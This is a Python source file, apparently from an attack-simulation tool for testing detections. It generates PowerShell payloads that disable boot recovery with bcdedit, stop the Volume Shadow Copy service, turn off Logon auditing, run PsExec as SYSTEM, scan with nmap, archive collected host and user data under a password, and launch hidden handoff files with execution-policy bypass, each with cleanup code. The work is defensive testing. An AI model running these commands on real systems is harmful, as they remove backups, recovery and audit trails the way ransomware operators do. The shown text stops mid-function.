        "try {\n"
        "  $ext = [IO.Path]::GetExtension($src).ToLowerInvariant()\n"
        "  $quoted = '\"' + $src + '\"'\n"
        "  if ($ext -eq '.cmd' -or $ext -eq '.bat') {\n"
        "    $p = Start-Process -FilePath 'cmd.exe' -ArgumentList '/c', $quoted "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  } elseif ($ext -eq '.ps1') {\n"
        "    $p = Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile',"
        "'-ExecutionPolicy','Bypass','-File',$quoted -PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  } else {\n"
        "    $p = Start-Process -FilePath $src -PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  }\n"
        "  $r.started = $true\n"
        "  if ($p.WaitForExit(15000)) { $r.exit_code = $p.ExitCode; $r.executed = $true }\n"
        "  else {\n"
        "    $r.timed_out = $true\n"
        "    try { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } catch {}\n"
        "    $r.executed = $true\n"
        "  }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Milliseconds 500\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.executed -and $r.marker_created) { "
        "$r.result = 'executed the exact handoff file and its marker was written' }\n"
        "elseif ($r.executed) { $r.result = 'executed the handoff file (marker not observed)' }\n"
        "else { $r.result = 'handoff file execution was blocked or failed' }\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _staged_exec_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if not out.get("source_exists"):
        return False, (f"staged file missing ({str(out.get('path') or '')[:120]}); "
                       f"{out.get('exec_error') or 'handoff did not resolve'}")
    if out.get("hash_match") is False:
        return False, (f"staged file hash mismatch ({str(out.get('sha256'))[:16]} != "
                       f"{str(out.get('expected_sha256'))[:16]}); not executed")
    if out.get("executed"):
        return True, (f"executed exact handoff file {out.get('path')} "
                      f"(rc={out.get('exit_code')}, marker_created={out.get('marker_created')})")
    if out.get("exec_error"):
        return True, f"staged file execution attempted - blocked/failed ({str(out['exec_error'])[:100]})"
    return True, f"staged file execution attempted: {out.get('result') or 'no result'}"


def _staged_exec_cleanup(params):
    tag = params["tag"]
    marker_default = _staged_exec_paths(tag)
    marker = params.get("marker") or marker_default
    return (
        "$marker = [string](" + _q(marker) + ")\n"
        "if ([string]::IsNullOrWhiteSpace($marker)) { $marker = " + _q(marker_default) + " }\n"
        "if (Test-Path -LiteralPath $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "@{ removed = (-not (Test-Path -LiteralPath $marker)); marker = $marker } "
        "| ConvertTo-Json -Compress\n"
    )


def _pktmon_capture_execute(params):
    tag = params["tag"]
    etl = _p(tag, "capture.etl")
    return (
        _h() +
        "$etl = " + _q(etl) + "\n"
        "$r = [ordered]@{ technique = 'pktmon_capture'; etl = $etl }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $etl) | Out-Null\n"
        "& pktmon.exe filter add LogSim -p 445 -t tcp 2>&1 | Out-Null\n"
        "& pktmon.exe start --capture --pkt-size 64 --file-name $etl 2>&1 | Out-Null\n"
        "$r.started = ($LASTEXITCODE -eq 0)\n"
        "Start-Sleep -Seconds 6\n"
        "& pktmon.exe stop 2>&1 | Out-Null\n"
        "$r.stopped = ($LASTEXITCODE -eq 0)\n"
        "& pktmon.exe filter remove 2>&1 | Out-Null\n"
        "Start-Sleep -Seconds 2\n"
        "$r.capture_created = Test-Path $etl\n"
        "if ($r.capture_created) { $r.bytes = (Get-Item $etl).Length }\n"
        "if ($r.started) { $r.result = 'pktmon packet capture started and stopped' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _pktmon_cleanup(params):
    return (
        "& pktmon.exe stop 2>&1 | Out-Null\n"
        "& pktmon.exe filter remove 2>&1 | Out-Null\n"
        + _rm_cleanup(lambda p: [_p(p["tag"], "capture.etl")])(params)
    )


_BCDEDIT_HELPERS = (
    "function Get-LogSimRecoverySetting {\n"
    "  $h = [ordered]@{ captured = $false; recoveryenabled = $null }\n"
    "  try {\n"
    "    $enum = (& bcdedit.exe /enum '{current}' 2>&1 | Out-String)\n"
    "    $m = [regex]::Match($enum, '(?im)^\\s*recoveryenabled\\s+(Yes|No)\\s*$')\n"
    "    if ($m.Success) {\n"
    "      $h.captured = $true\n"
    "      $h.recoveryenabled = ($m.Groups[1].Value -ieq 'Yes')\n"
    "    }\n"
    "  } catch {}\n"
    "  return $h\n"
    "}\n"
    "function Set-LogSimRecoverySetting([bool]$enabled) {\n"
    "  $val = if ($enabled) { 'Yes' } else { 'No' }\n"
    "  try {\n"
    "    $out = (& bcdedit.exe /set '{default}' recoveryenabled $val 2>&1 | Out-String)\n"
    "    $rc = $LASTEXITCODE\n"
    "    return [ordered]@{ ok = ($rc -eq 0); rc = $rc; output = $out.Trim() }\n"
    "  } catch { return [ordered]@{ ok = $false; rc = -1; output = $_.Exception.Message } }\n"
    "}\n"
)


def _bcdedit_recovery_execute(params):
    tag = params.get("tag") or "bcd"
    state = _p(tag, "bcdedit.state.json")
    sustain = "$true" if _sustain_enabled(params) else "$false"
    return (
        _h() +
        _BCDEDIT_HELPERS +
        "$state = " + _q(state) + "\n"
        "$sustain = " + sustain + "\n"
        "$r = [ordered]@{ technique = 'bcdedit_recovery'; state_file = $state }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $state) | Out-Null\n"
        "$orig = Get-LogSimRecoverySetting\n"
        "$captured = [bool]$orig.captured\n"
        "$r.original_captured = $captured\n"
        "if ($captured) { $r.original_recovery_enabled = [bool]$orig.recoveryenabled }\n"
        "if (-not $captured) {\n"
        "  $r.disabled = $false; $r.changed = $false; $r.restore_deferred = $false\n"
        "  $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.exec_error = 'could not read original recoveryenabled setting; not modified'\n"
        "  $r.result = 'bcdedit read failed; no change made'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "if (-not [bool]$orig.recoveryenabled) {\n"
        "  $r.disabled = $true; $r.changed = $false; $r.restore_deferred = $false\n"
        "  $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'recovery already disabled; no change made'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "$stateSaved = $false\n"
        "try {\n"
        "  $stateObj = [ordered]@{ technique = 'bcdedit_recovery'; "
        "original_recovery_enabled = [bool]$orig.recoveryenabled; "
        "captured_at = (Get-Date).ToString('o') }\n"
        "  $stateObj | ConvertTo-Json -Depth 8 -Compress | "
        "Set-Content -Path $state -Encoding ASCII -ErrorAction Stop\n"
        "  $stateSaved = Test-Path $state\n"
        "} catch { $r.state_error = $_.Exception.Message }\n"
        "$setRes = Set-LogSimRecoverySetting $false\n"
        "$r.apply_rc = $setRes.rc\n"
        "if (-not $setRes.ok) { $r.apply_error = $setRes.output }\n"
        "$now = Get-LogSimRecoverySetting\n"
        "$r.disabled = [bool]($now.captured -and (-not [bool]$now.recoveryenabled))\n"
        "$r.changed = [bool]($now.captured -and ([bool]$now.recoveryenabled -ne [bool]$orig.recoveryenabled))\n"
        "if (-not $r.changed) {\n"
        "  if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "  $r.restore_deferred = $false; $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'recovery disable blocked or made no change'\n"
        "  if ($setRes.output) { $r.exec_error = $setRes.output }\n"
        "} elseif ($sustain -and $stateSaved) {\n"
        "  $r.restore_deferred = $true; $r.cleanup_needed = $true; $r.reverted = $false\n"
        "  $r.result = 'recovery disabled; original setting held until cleanup'\n"
        "} else {\n"
        "  $restoreRes = Set-LogSimRecoverySetting ([bool]$orig.recoveryenabled)\n"
        "  $cur = Get-LogSimRecoverySetting\n"
        "  $r.reverted = [bool]($restoreRes.ok -and $cur.captured -and "
        "([bool]$cur.recoveryenabled -eq [bool]$orig.recoveryenabled))\n"
        "  if ($r.reverted) {\n"
        "    if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $false\n"
        "    $r.result = 'recovery disabled then restored to original setting'\n"
        "  } else {\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $true\n"
        "    $r.restore_error = 'failed to restore original recovery setting; cleanup will retry'\n"
        "    $r.result = 'recovery disabled; restore pending in cleanup'\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _bcdedit_recovery_cleanup(params):
    tag = params.get("tag") or "bcd"
    state = _p(tag, "bcdedit.state.json")
    return (
        _h() +
        _BCDEDIT_HELPERS +
        "$state = " + _q(state) + "\n"
        "$r = [ordered]@{ technique = 'bcdedit_recovery_cleanup'; state_file = $state; "
        "removed = $true; restored = $false }\n"
        "if (-not (Test-Path $state)) {\n"
        "  $r.already_clean = $true\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "try {\n"
        "  $obj = Get-Content -Path $state -Raw -ErrorAction Stop | ConvertFrom-Json -ErrorAction Stop\n"
        "  $want = [bool]$obj.original_recovery_enabled\n"
        "  $setRes = Set-LogSimRecoverySetting $want\n"
        "  $cur = Get-LogSimRecoverySetting\n"
        "  $r.restored = [bool]($setRes.ok -and $cur.captured -and "
        "([bool]$cur.recoveryenabled -eq $want))\n"
        "  if ($r.restored) {\n"
        "    Remove-Item -Force $state -ErrorAction SilentlyContinue\n"
        "    $r.removed = -not (Test-Path $state)\n"
        "  } else {\n"
        "    $r.removed = $false\n"
        "    $r.restore_error = 'could not restore original recoveryenabled setting'\n"
        "  }\n"
        "} catch { $r.removed = $false; $r.restore_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


# ── Service stop (T1489): disable/stop Volume Shadow Copy, reversible ──────────
_SERVICE_HELPERS = (
    "function Get-LogSimSvcState([string]$svc) {\n"
    "  $h = [ordered]@{ captured = $false; exists = $false; start = $null; running = $false }\n"
    "  try {\n"
    "    $key = 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\' + $svc\n"
    "    if (Test-Path $key) {\n"
    "      $h.exists = $true\n"
    "      $h.start = [int](Get-ItemProperty -Path $key -Name Start -ErrorAction Stop).Start\n"
    "      try { $s = Get-Service -Name $svc -ErrorAction Stop; "
    "$h.running = ($s.Status -eq 'Running') } catch {}\n"
    "      $h.captured = $true\n"
    "    }\n"
    "  } catch {}\n"
    "  return $h\n"
    "}\n"
    "function Set-LogSimSvcStart([string]$svc, [int]$startMode) {\n"
    "  $arg = switch ($startMode) { 2 { 'auto' } 3 { 'demand' } 4 { 'disabled' } "
    "default { 'demand' } }\n"
    "  try {\n"
    "    $out = (& sc.exe config $svc 'start=' $arg 2>&1 | Out-String)\n"
    "    $rc = $LASTEXITCODE\n"
    "    return [ordered]@{ ok = ($rc -eq 0); rc = $rc; output = $out.Trim() }\n"
    "  } catch { return [ordered]@{ ok = $false; rc = -1; output = $_.Exception.Message } }\n"
    "}\n"
    "function Stop-LogSimSvc([string]$svc) {\n"
    "  try {\n"
    "    $out = (& sc.exe stop $svc 2>&1 | Out-String)\n"
    "    return [ordered]@{ rc = $LASTEXITCODE; output = $out.Trim() }\n"
    "  } catch { return [ordered]@{ rc = -1; output = $_.Exception.Message } }\n"
    "}\n"
    "function Start-LogSimSvc([string]$svc) {\n"
    "  try {\n"
    "    $out = (& sc.exe start $svc 2>&1 | Out-String)\n"
    "    return [ordered]@{ rc = $LASTEXITCODE; output = $out.Trim() }\n"
    "  } catch { return [ordered]@{ rc = -1; output = $_.Exception.Message } }\n"
    "}\n"
)


def _backup_service_stop_execute(params):
    tag = params["tag"]
    svc = "VSS"
    state = _p(tag, "backup-service.state.json")
    sustain = "$true" if _sustain_enabled(params) else "$false"
    return (
        _h() +
        _SERVICE_HELPERS +
        "$svc = " + _q(svc) + "\n"
        "$state = " + _q(state) + "\n"
        "$sustain = " + sustain + "\n"
        "$r = [ordered]@{ technique = 'backup_service_stop'; service = $svc; state_file = $state }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $state) | Out-Null\n"
        "$orig = Get-LogSimSvcState $svc\n"
        "$captured = [bool]$orig.captured\n"
        "$r.original_captured = $captured\n"
        "if (-not $captured) {\n"
        "  $r.disabled = $false; $r.changed = $false; $r.restore_deferred = $false\n"
        "  $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.exec_error = 'could not read VSS service state; not modified'\n"
        "  $r.result = 'service state read failed; no change made'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "$r.original_start = [int]$orig.start\n"
        "$r.original_running = [bool]$orig.running\n"
        "$stateSaved = $false\n"
        "try {\n"
        "  $stateObj = [ordered]@{ technique = 'backup_service_stop'; service = $svc; "
        "original_start = [int]$orig.start; original_running = [bool]$orig.running; "
        "captured_at = (Get-Date).ToString('o') }\n"
        "  $stateObj | ConvertTo-Json -Depth 8 -Compress | "
        "Set-Content -Path $state -Encoding ASCII -ErrorAction Stop\n"
        "  $stateSaved = Test-Path $state\n"
        "} catch { $r.state_error = $_.Exception.Message }\n"
        "$cfg = Set-LogSimSvcStart $svc 4\n"
        "$r.config_rc = $cfg.rc\n"
        "if (-not $cfg.ok) { $r.config_output = $cfg.output }\n"
        "$stop = Stop-LogSimSvc $svc\n"
        "$r.stop_rc = $stop.rc\n"
        "if ($stop.rc -ne 0) { $r.stop_output = $stop.output }\n"
        "Start-Sleep -Seconds 2\n"
        "$after = Get-LogSimSvcState $svc\n"
        "$r.disabled = [bool]($after.captured -and ([int]$after.start -eq 4))\n"
        "$r.stopped = [bool]($after.captured -and (-not [bool]$after.running))\n"
        "$r.changed = [bool]($after.captured -and (([int]$after.start -ne [int]$orig.start) -or "
        "([bool]$after.running -ne [bool]$orig.running)))\n"
        "if (-not $r.changed) {\n"
        "  if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "  $r.restore_deferred = $false; $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'backup service stop blocked or made no change'\n"
        "  if ($cfg.output) { $r.exec_error = $cfg.output }\n"
        "} elseif ($sustain -and $stateSaved) {\n"
        "  $r.restore_deferred = $true; $r.cleanup_needed = $true; $r.reverted = $false\n"
        "  $r.result = 'VSS service disabled/stopped; original state held until cleanup'\n"
        "} else {\n"
        "  $restoreCfg = Set-LogSimSvcStart $svc ([int]$orig.start)\n"
        "  $startRes = $null\n"
        "  if ([bool]$orig.running) { $startRes = Start-LogSimSvc $svc; Start-Sleep -Seconds 2 }\n"
        "  $cur = Get-LogSimSvcState $svc\n"
        "  $startOk = (-not [bool]$orig.running) -or ($cur.running)\n"
        "  $r.reverted = [bool]($restoreCfg.ok -and $cur.captured -and "
        "([int]$cur.start -eq [int]$orig.start) -and $startOk)\n"
        "  if ($r.reverted) {\n"
        "    if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $false\n"
        "    $r.result = 'VSS service disabled/stopped then restored to original state'\n"
        "  } else {\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $true\n"
        "    $r.restore_error = 'failed to restore VSS service state; cleanup will retry'\n"
        "    $r.result = 'VSS service disabled/stopped; restore pending in cleanup'\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _backup_service_stop_cleanup(params):
    tag = params["tag"]
    state = _p(tag, "backup-service.state.json")
    return (
        _h() +
        _SERVICE_HELPERS +
        "$state = " + _q(state) + "\n"
        "$r = [ordered]@{ technique = 'backup_service_stop_cleanup'; state_file = $state; "
        "removed = $true; restored = $false }\n"
        "if (-not (Test-Path $state)) {\n"
        "  $r.already_clean = $true\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "try {\n"
        "  $obj = Get-Content -Path $state -Raw -ErrorAction Stop | ConvertFrom-Json -ErrorAction Stop\n"
        "  $svc = [string]$obj.service\n"
        "  if (-not $svc) { throw 'state has no service name' }\n"
        "  $wantStart = [int]$obj.original_start\n"
        "  $wantRunning = [bool]$obj.original_running\n"
        "  $cfg = Set-LogSimSvcStart $svc $wantStart\n"
        "  if ($wantRunning) { $null = Start-LogSimSvc $svc; Start-Sleep -Seconds 2 }\n"
        "  $cur = Get-LogSimSvcState $svc\n"
        "  $runOk = (-not $wantRunning) -or [bool]$cur.running\n"
        "  $r.restored = [bool]($cfg.ok -and $cur.captured -and "
        "([int]$cur.start -eq $wantStart) -and $runOk)\n"
        "  if ($r.restored) {\n"
        "    Remove-Item -Force $state -ErrorAction SilentlyContinue\n"
        "    $r.removed = -not (Test-Path $state)\n"
        "  } else {\n"
        "    $r.removed = $false\n"
        "    $r.restore_error = 'could not restore original VSS service state'\n"
        "  }\n"
        "} catch { $r.removed = $false; $r.restore_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


_AUDITPOL_HELPERS = (
    "function Get-LogSimAuditState {\n"
    "  $h = [ordered]@{ captured = $false; success = $false; failure = $false; setting = '' }\n"
    "  try {\n"
    "    $out = (& auditpol.exe /get /subcategory:'Logon' /r 2>&1 | Out-String)\n"
    "    $line = @($out -split '\\r?\\n' | Where-Object { $_ -match 'Logon' -and "
    "$_ -match '(Success|Failure|No Auditing)' }) | Select-Object -Last 1\n"
    "    if (-not $line) {\n"
    "      $out = (& auditpol.exe /get /subcategory:'Logon' 2>&1 | Out-String)\n"
    "      $line = @($out -split '\\r?\\n' | Where-Object { $_ -match 'Logon' -and "
    "$_ -match '(Success|Failure|No Auditing)' }) | Select-Object -Last 1\n"
    "    }\n"
    "    if ($line) {\n"
    "      if ($line -match 'Success\\s+and\\s+Failure') "
    "{ $h.success = $true; $h.failure = $true; $h.setting = 'Success and Failure' }\n"
    "      elseif ($line -match '\\bSuccess\\b') "
    "{ $h.success = $true; $h.failure = $false; $h.setting = 'Success' }\n"
    "      elseif ($line -match '\\bFailure\\b') "
    "{ $h.success = $false; $h.failure = $true; $h.setting = 'Failure' }\n"
    "      else { $h.success = $false; $h.failure = $false; $h.setting = 'No Auditing' }\n"
    "      $h.captured = $true\n"
    "    }\n"
    "  } catch {}\n"
    "  return $h\n"
    "}\n"
    "function Set-LogSimAuditState($success, $failure) {\n"
    "  $s = if ($success) { 'enable' } else { 'disable' }\n"
    "  $f = if ($failure) { 'enable' } else { 'disable' }\n"
    "  $out = (& auditpol.exe /set /subcategory:'Logon' \"/success:$s\" \"/failure:$f\" 2>&1 | Out-String)\n"
    "  return ($LASTEXITCODE -eq 0)\n"
    "}\n"
    "function Test-LogSimAuditState($orig) {\n"
    "  $cur = Get-LogSimAuditState\n"
    "  if (-not $cur.captured) { return $false }\n"
    "  return ([bool]$cur.success -eq [bool]$orig.success) -and "
    "([bool]$cur.failure -eq [bool]$orig.failure)\n"
    "}\n"
)


def _auditpol_disable_execute(params):
    tag = params["tag"]
    state = _p(tag, "auditpol.state.json")
    sustain = "$true" if _sustain_enabled(params) else "$false"
    return (
        _h() +
        _AUDITPOL_HELPERS +
        "$state = " + _q(state) + "\n"
        "$sustain = " + sustain + "\n"
        "$r = [ordered]@{ technique = 'auditpol_disable'; subcategory = 'Logon'; state_file = $state }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $state) | Out-Null\n"
        "$orig = Get-LogSimAuditState\n"
        "$captured = [bool]$orig.captured\n"
        "$r.original_captured = $captured\n"
        "if ($captured) {\n"
        "  $r.original_setting = [string]$orig.setting\n"
        "  $r.original_success = [bool]$orig.success\n"
        "  $r.original_failure = [bool]$orig.failure\n"
        "}\n"
        "if (-not $captured) {\n"
        "  $r.disabled = $false; $r.changed = $false; $r.restore_deferred = $false\n"
        "  $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.exec_error = 'could not read original Logon audit policy; not modified'\n"
        "  $r.result = 'audit policy read failed; no change made'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "if ((-not [bool]$orig.success) -and (-not [bool]$orig.failure)) {\n"
        "  $r.disabled = $true; $r.changed = $false; $r.restore_deferred = $false\n"
        "  $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'Logon auditing already disabled; no change made'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "$stateSaved = $false\n"
        "try {\n"
        "  $stateObj = [ordered]@{ technique = 'auditpol_disable'; subcategory = 'Logon'; "
        "original_success = [bool]$orig.success; original_failure = [bool]$orig.failure; "
        "original_setting = [string]$orig.setting; captured_at = (Get-Date).ToString('o') }\n"
        "  $stateObj | ConvertTo-Json -Depth 8 -Compress | "
        "Set-Content -Path $state -Encoding ASCII -ErrorAction Stop\n"
        "  $stateSaved = Test-Path $state\n"
        "} catch { $r.state_error = $_.Exception.Message }\n"
        "$r.apply_rc = -1\n"
        "try { $null = Set-LogSimAuditState $false $false; $r.apply_rc = $LASTEXITCODE } catch { $r.apply_error = $_.Exception.Message }\n"
        "$now = Get-LogSimAuditState\n"
        "$r.disabled = [bool]($now.captured -and (-not [bool]$now.success) -and (-not [bool]$now.failure))\n"
        "$r.changed = [bool]($now.captured -and (([bool]$now.success -ne [bool]$orig.success) -or "
        "([bool]$now.failure -ne [bool]$orig.failure)))\n"
        "if (-not $r.changed) {\n"
        "  if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "  $r.restore_deferred = $false; $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'audit policy disable blocked or made no change'\n"
        "} elseif ($sustain -and $stateSaved) {\n"
        "  $r.restore_deferred = $true; $r.cleanup_needed = $true; $r.reverted = $false\n"
        "  $r.result = 'Logon auditing disabled; original policy held until cleanup'\n"
        "} else {\n"
        "  $ok = Set-LogSimAuditState ([bool]$orig.success) ([bool]$orig.failure)\n"
        "  $verified = Test-LogSimAuditState $orig\n"
        "  $r.reverted = [bool]($ok -and $verified)\n"
        "  if ($r.reverted) {\n"
        "    if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $false\n"
        "    $r.result = 'Logon auditing disabled then restored to original policy'\n"
        "  } else {\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $true\n"
        "    $r.restore_error = 'failed to restore original audit policy; cleanup will retry'\n"
        "    $r.result = 'Logon auditing disabled; restore pending in cleanup'\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _auditpol_disable_cleanup(params):
    tag = params["tag"]
    state = _p(tag, "auditpol.state.json")
    return (
        _h() +
        _AUDITPOL_HELPERS +
        "$state = " + _q(state) + "\n"
        "$r = [ordered]@{ technique = 'auditpol_disable_cleanup'; state_file = $state; "
        "removed = $true; restored = $false }\n"
        "if (-not (Test-Path $state)) {\n"
        "  $r.already_clean = $true\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "try {\n"
        "  $obj = Get-Content -Path $state -Raw -ErrorAction Stop | ConvertFrom-Json -ErrorAction Stop\n"
        "  $orig = [ordered]@{ success = [bool]$obj.original_success; failure = [bool]$obj.original_failure }\n"
        "  $ok = Set-LogSimAuditState $orig.success $orig.failure\n"
        "  $verified = Test-LogSimAuditState $orig\n"
        "  $r.restored = [bool]($ok -and $verified)\n"
        "  if ($r.restored) {\n"
        "    Remove-Item -Force $state -ErrorAction SilentlyContinue\n"
        "    $r.removed = -not (Test-Path $state)\n"
        "  } else {\n"
        "    $r.removed = $false\n"
        "    $r.restore_error = 'could not restore original audit policy'\n"
        "  }\n"
        "} catch { $r.removed = $false; $r.restore_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Tranche 3 -- staged hacktools (Kickstarter Stage-ExtraTools)
#
# The download/write of a known hacktool is itself a detection class this tenant has
# never exercised, and running it adds the execution-side verdict. Every payload
# reports `missing` (and judges False) when the tool was not staged, so "not staged"
# is never mistaken for "the detector missed it".
# ══════════════════════════════════════════════════════════════════════════════

def _tool_guard(tool_path: str) -> str:
    """Missing-tool early exit shared by the staged payloads (prints one JSON line)."""
    return (
        "$exe = " + _q(tool_path) + "\n"
        "if (-not (Test-Path $exe)) { @{ tool = (Split-Path $exe -Leaf); missing = $true } "
        "| ConvertTo-Json -Compress; return }\n"
    )


def _tool_judge(label: str, tool: str):
    def judge(rc, out):
        if not out:
            return False, f"no result from payload (rc={rc})"
        if out.get("missing"):
            return False, (f"{tool} not staged on the box -- run the Kickstarter "
                           "(Stage-ExtraTools) or copy it to " + TOOLS_DIR)
        if out.get("exec_error") and not out.get("result"):
            return True, f"{label} attempted — {str(out['exec_error'])[:100]}"
        return True, f"{label}: {out.get('result') or 'executed'}"
    return judge


def _psexec_local_execute(params):
    tag = params["tag"]
    bat, marker = _p(tag, "psexec.cmd"), _p(tag, "psexec.marker")
    return (
        _h() +
        _tool_guard(PSEXEC) +
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'psexec_local'; exe = $exe; bat = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho psexec-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        "try {\n"
        "  & $exe -accepteula -nobanner -s '\\\\127.0.0.1' cmd.exe /c $bat 2>&1 | Out-Null\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 4\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'PsExec ran the command as SYSTEM over the local admin share' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _psexec_cleanup(params):
    files = ",".join(_q(f) for f in (_p(params["tag"], "psexec.cmd"),
                                     _p(params["tag"], "psexec.marker")))
    return (
        "& sc.exe delete PSEXESVC 2>&1 | Out-Null\n"
        "foreach ($p in @(" + files + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _nmap_scan_execute(params):
    tag = params["tag"]
    out = _p(tag, "nmap.txt")
    return (
        _h() +
        _tool_guard(NMAP) +
        "$out = " + _q(out) + "\n"
        "$r = [ordered]@{ technique = 'nmap_scan'; out = $out; exe = $exe }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $out) | Out-Null\n"
        "try {\n"
        "  & $exe -Pn -sT -p 445,3389,5985,47001 --host-timeout 60s -oN $out 127.0.0.1 2>&1 | Out-Null\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r.report = (Test-Path $out) -and "
        "((Get-Content $out -Raw -ErrorAction SilentlyContinue) -match 'Nmap scan report')\n"
        "if ($r.report) { $r.result = 'nmap connect scan of localhost completed' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _nmap_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "nmap.txt")])(params)


def _archive_collected_execute(params):
    tag = params["tag"]
    d, arc = _p(tag, "collect"), _p(tag, "collected.7z")
    return (
        _h() +
        _tool_guard(SEVENZR) +
        "$dir = " + _q(d) + "\n"
        "$arc = " + _q(arc) + "\n"
        "$pw = " + _q(f"Logsim!{tag}") + "\n"
        "$r = [ordered]@{ technique = 'archive_collected'; archive = $arc; exe = $exe }\n"
        "New-Item -ItemType Directory -Force -Path $dir | Out-Null\n"
        "Set-Content -Path (Join-Path $dir 'host.txt') -Value ($env:COMPUTERNAME + ' ' + $env:USERNAME) -Encoding ASCII\n"
        "Set-Content -Path (Join-Path $dir 'net.txt') -Value ((ipconfig /all | Out-String)) -Encoding ASCII\n"
        "Set-Content -Path (Join-Path $dir 'names.txt') -Value "
        "((Get-LocalUser -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name) -join \"`n\") -Encoding ASCII\n"
        "if (Test-Path $arc) { Remove-Item -Force $arc -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  & $exe a -t7z ('-p' + $pw) $arc (Join-Path $dir '*') 2>&1 | Out-Null\n"
        "  $r.rc = $LASTEXITCODE; $r.created = (Test-Path $arc)\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) { $r.bytes = (Get-Item $arc).Length; $r.result = 'collected host data archived with a password' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _archive_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "collected.7z"),
                                  _p(p["tag"], "collect")])(params)


def _plink_auth_execute(params):
    return (
        _h() +
        _tool_guard(PLINK) +
        "$r = [ordered]@{ technique = 'plink_auth'; target = '127.0.0.1:22'; exe = $exe }\n"
        "try {\n"
        "  $o = & $exe -batch -no-antispoof -P 22 -l logsim -pw 'Logsim!bad1' 127.0.0.1 exit 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true\n"
        "  $r.output = ($o.Trim() -split \"`r?`n\" | Select-Object -First 3) -join ' | '\n"
